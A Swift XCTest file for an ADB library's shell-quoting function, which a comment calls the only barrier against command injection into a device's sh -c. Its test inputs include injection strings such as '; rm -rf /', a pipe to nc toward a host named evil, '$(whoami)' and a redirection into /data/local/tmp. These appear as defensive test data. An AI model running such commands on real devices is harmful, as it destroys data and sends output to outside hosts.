import XCTest
@testable import ADBKit

/// `adbShellQuote` 是命令注入的唯一防线：ADB 的 shell 服务把参数原样交给设备上的
/// `sh -c`，任何用户可控的路径 / 包名都会经过它。这些用例锁住转义行为本身。
final class ShellQuoteTests: XCTestCase {

    func testPlainValueGetsSingleQuoted() {
        XCTAssertEqual(adbShellQuote("hello"), "'hello'")
        XCTAssertEqual(adbShellQuote("/sdcard/Download"), "'/sdcard/Download'")
    }

    func testEmbeddedSingleQuoteIsEscaped() {
        // POSIX 的标准写法：结束当前引号、插入转义的引号、重新开引号。
        XCTAssertEqual(adbShellQuote("it's"), "'it'\\''s'")
        XCTAssertEqual(adbShellQuote("'"), "''\\'''")
        XCTAssertEqual(adbShellQuote("a'b'c"), "'a'\\''b'\\''c'")
    }

    func testCommandSeparatorsStayInsideQuotes() {
        XCTAssertEqual(adbShellQuote("; rm -rf /"), "'; rm -rf /'")
        XCTAssertEqual(adbShellQuote("a && reboot"), "'a && reboot'")
        XCTAssertEqual(adbShellQuote("a || b"), "'a || b'")
        XCTAssertEqual(adbShellQuote("a | nc evil 1234"), "'a | nc evil 1234'")
    }

    func testCommandSubstitutionStaysInsideQuotes() {
        XCTAssertEqual(adbShellQuote("$(whoami)"), "'$(whoami)'")
        XCTAssertEqual(adbShellQuote("`id`"), "'`id`'")
        XCTAssertEqual(adbShellQuote("${HOME}"), "'${HOME}'")
    }

    func testGlobsAndRedirectionsStayInsideQuotes() {
        XCTAssertEqual(adbShellQuote("*"), "'*'")
        XCTAssertEqual(adbShellQuote("a > /data/local/tmp/x"), "'a > /data/local/tmp/x'")
        XCTAssertEqual(adbShellQuote("~"), "'~'")
    }

    func testEmptyStringStillProducesTwoQuotes() {
        XCTAssertEqual(adbShellQuote(""), "''")
    }

    func testNewlinesAndTabsArePreservedLiterally() {
        XCTAssertEqual(adbShellQuote("a\nb"), "'a\nb'")
        XCTAssertEqual(adbShellQuote("a\tb"), "'a\tb'")
    }

    func testNonASCIIFilenamesSurvive() {
        XCTAssertEqual(adbShellQuote("/sdcard/照片 1.jpg"), "'/sdcard/照片 1.jpg'")
        XCTAssertEqual(adbShellQuote("emoji-🙂.png"), "'emoji-🙂.png'")
    }

    func testLeadingDashIsQuotedSoItCannotBecomeAFlag() {
        XCTAssertEqual(adbShellQuote("-rf"), "'-rf'")
    }
}
